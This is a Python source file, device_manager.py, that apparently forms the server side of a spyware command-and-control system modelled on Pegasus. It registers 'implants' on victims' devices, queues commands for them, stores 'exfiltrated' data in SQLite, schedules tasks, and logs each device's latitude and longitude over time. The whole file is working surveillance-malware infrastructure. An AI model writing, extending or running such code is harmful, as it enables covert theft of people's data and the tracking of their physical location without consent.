#!/usr/bin/env python3
"""
device_manager.py — Device management with persistence, geolocation,
command queue, task scheduling, and data exfiltration storage.
"""

import json
import os
import time
import sqlite3
import threading
import base64
import hashlib
from datetime import datetime, timezone, timedelta
from typing import Dict, Optional, List, Any
from pathlib import Path
from collections import deque
import logging

log = logging.getLogger('DeviceMgr')


class DeviceManager:
    """
    Manages all connected implants/devices.
    Stores device info, command queues, exfiltrated data, and task schedules.
    Uses SQLite for persistence (like Pegasus's PostgreSQL backend).
    """
    
    def __init__(self, db_path: str = "data/pegasus.db"):
        self.db_path = db_path
        self.devices: Dict[str, dict] = {}
        self.command_queues: Dict[str, deque] = {}
        self.exfiltrated_data: Dict[str, list] = {}
        self._lock = threading.Lock()
        self._init_db()
    
    def _init_db(self):
        """Initialize SQLite database with schema."""
        os.makedirs(os.path.dirname(self.db_path) if os.path.dirname(self.db_path) else ".", exist_ok=True)
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS devices (
                device_id TEXT PRIMARY KEY,
                device_name TEXT,
                device_type TEXT,
                os_version TEXT,
                first_seen TEXT,
                last_seen TEXT,
                ip_address TEXT,
                country TEXT,
                city TEXT,
                latitude REAL,
                longitude REAL,
                online INTEGER DEFAULT 0,
                capabilities TEXT,
                metadata TEXT
            )
        """)
        
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS commands (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                command TEXT,
                status TEXT DEFAULT 'pending',
                created_at TEXT,
                executed_at TEXT,
                result TEXT,
                FOREIGN KEY (device_id) REFERENCES devices(device_id)
            )
        """)
        
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS exfiltrated_data (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                data_type TEXT,
                content TEXT,
                timestamp TEXT,
                file_path TEXT,
                size INTEGER,
                FOREIGN KEY (device_id) REFERENCES devices(device_id)
            )
        """)
        
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS scheduled_tasks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                task_type TEXT,
                interval_seconds INTEGER,
                last_run TEXT,
                enabled INTEGER DEFAULT 1,
                FOREIGN KEY (device_id) REFERENCES devices(device_id)
            )
        """)
        
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS geo_log (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                latitude REAL,
                longitude REAL,
                timestamp TEXT,
                accuracy REAL,
                FOREIGN KEY (device_id) REFERENCES devices(device_id)
            )
        """)
        
        conn.commit()
        conn.close()
    
    def register_device(self, device_id: str, **kwargs) -> bool:
        """Register or update a device."""
        now = datetime.now(timezone.utc).isoformat()
        
        with self._lock:
            if device_id in self.devices:
                self.devices[device_id].update(kwargs)
                self.devices[device_id]["last_seen"] = now
                self.devices[device_id]["online"] = True
            else:
                self.devices[device_id] = {
                    "device_id": device_id,
                    "device_name": kwargs.get("device_name", "Unknown"),
                    "device_type": kwargs.get("device_type", "android"),
                    "os_version": kwargs.get("os_version", "unknown"),
                    "first_seen": now,
                    "last_seen": now,
                    "ip_address": kwargs.get("ip_address", ""),
                    "country": kwargs.get("country", ""),
                    "city": kwargs.get("city", ""),
                    "latitude": kwargs.get("latitude", 0.0),
                    "longitude": kwargs.get("longitude", 0.0),
                    "online": True,
                    "capabilities": kwargs.get("capabilities", []),
                    "metadata": kwargs.get("metadata", {}),
                    "battery_level": kwargs.get("battery_level", 100),
                    "signal_strength": kwargs.get("signal_strength", 0),
                }
                self.command_queues[device_id] = deque()
                self.exfiltrated_data[device_id] = []
            
            # Persist to DB
            self._persist_device(device_id)
            
            return True
    
    def _persist_device(self, device_id: str):
        """Save device to SQLite."""
        try:
            dev = self.devices[device_id]
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            cursor.execute("""
                INSERT OR REPLACE INTO devices 
                (device_id, device_name, device_type, os_version, first_seen, 
                 last_seen, ip_address, country, city, latitude, longitude, 
                 online, capabilities, metadata)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                device_id, dev.get("device_name", ""), dev.get("device_type", ""),
                dev.get("os_version", ""), dev.get("first_seen", ""),
                dev.get("last_seen", ""), dev.get("ip_address", ""),
                dev.get("country", ""), dev.get("city", ""),
                dev.get("latitude", 0.0), dev.get("longitude", 0.0),
                1 if dev.get("online") else 0,
                json.dumps(dev.get("capabilities", [])),
                json.dumps(dev.get("metadata", {}))
            ))
            conn.commit()
            conn.close()
        except Exception as e:
            log.error(f"DB persist error: {e}")
    
    def update_geolocation(self, device_id: str, lat: float, lng: float, 
                          accuracy: float = 0.0, country: str = "", 
                          city: str = ""):
        """Update device geolocation."""
        now = datetime.now(timezone.utc).isoformat()
        with self._lock:
            if device_id in self.devices:
                self.devices[device_id]["latitude"] = lat
                self.devices[device_id]["longitude"] = lng
                self.devices[device_id]["country"] = country or self.devices[device_id].get("country", "")
                self.devices[device_id]["city"] = city or self.devices[device_id].get("city", "")
                self._persist_device(device_id)
            
            # Log geo to DB
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            cursor.execute("""
                INSERT INTO geo_log (device_id, latitude, longitude, timestamp, accuracy)
                VALUES (?, ?, ?, ?, ?)
            """, (device_id, lat, lng, now, accuracy))
            conn.commit()
            conn.close()
    
    def queue_command(self, device_id: str, command: dict) -> bool:
        """Queue a command for a device."""
        with self._lock:
            if device_id not in self.command_queues:
                return False
            
            cmd = {
                "id": hashlib.md5(f"{device_id}_{time.time()}_{command.get('type','')}".encode()).hexdigest()[:12],
                "device_id": device_id,
                "command": command,
                "status": "pending",
                "created_at": datetime.now(timezone.utc).isoformat(),
                "type": command.get("type", "unknown")
            }
            self.command_queues[device_id].append(cmd)
            
            # Persist
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            cursor.execute("""
                INSERT INTO commands (device_id, command, status, created_at)
                VALUES (?, ?, ?, ?)
            """, (device_id, json.dumps(command), "pending", cmd["created_at"]))
            conn.commit()
            conn.close()
            
            return True
    
    def get_pending_commands(self, device_id: str, max_count: int = 10) -> List[dict]:
        """Get and remove pending commands for a device."""
        commands = []
        with self._lock:
            queue = self.command_queues.get(device_id, deque())
            while len(commands) < max_count and queue:
                cmd = queue.popleft()
                commands.append(cmd)
        return commands
    
    def mark_command_executed(self, device_id: str, command_id: str, 
                              result: dict = None):
        """Mark a command as executed."""
        now = datetime.now(timezone.utc).isoformat()
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute("""
            UPDATE commands SET status='executed', executed_at=?, result=?
            WHERE device_id=? AND id=?
        """, (now, json.dumps(result or {}), device_id, command_id))
        conn.commit()
        conn.close()
    
    def store_exfiltrated_data(self, device_id: str, data_type: str, 
                               content: str, file_path: str = ""):
        """Store exfiltrated data from a device."""
        now = datetime.now(timezone.utc).isoformat()
        size = len(content)
        
        with self._lock:
            if device_id not in self.exfiltrated_data:
                self.exfiltrated_data[device_id] = []
            self.exfiltrated_data[device_id].append({
                "type": data_type,
                "content": content,
                "timestamp": now,
                "size": size
            })
        
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute("""
            INSERT INTO exfiltrated_data (device_id, data_type, content, timestamp, file_path, size)
            VALUES (?, ?, ?, ?, ?, ?)
        """, (device_id, data_type, content[:10000], now, file_path, size))
        conn.commit()
        conn.close()
    
    def get_device(self, device_id: str) -> Optional[dict]:
        return self.devices.get(device_id)
    
    def get_all_devices(self) -> Dict[str, dict]:
        return self.devices.copy()
    
    def get_online_count(self) -> int:
        return sum(1 for d in self.devices.values() if d.get("online"))
    
    def set_offline(self, device_id: str):
        with self._lock:
            if device_id in self.devices:
                self.devices[device_id]["online"] = False
                self.devices[device_id]["last_seen"] = datetime.now(timezone.utc).isoformat()
                self._persist_device(device_id)
    
    def get_stats(self) -> dict:
        """Get aggregate statistics."""
        total = len(self.devices)
        online = self.get_online_count()
        
        # Count by OS type
        os_types = {}
        for d in self.devices.values():
            dtype = d.get("device_type", "unknown")
            os_types[dtype] = os_types.get(dtype, 0) + 1
        
        # Count by country
        countries = {}
        for d in self.devices.values():
            c = d.get("country", "Unknown")
            countries[c] = countries.get(c, 0) + 1
        
        # Total exfiltrated data
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute("SELECT COUNT(*), SUM(size) FROM exfiltrated_data")
        row = cursor.fetchone()
        total_files = row[0] if row[0] else 0
        total_size = row[1] if row[1] else 0
        conn.close()
        
        return {
            "total_devices": total,
            "online_devices": online,
            "offline_devices": total - online,
            "os_types": os_types,
            "countries": countries,
            "total_exfiltrated_files": total_files,
            "total_exfiltrated_size": total_size,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }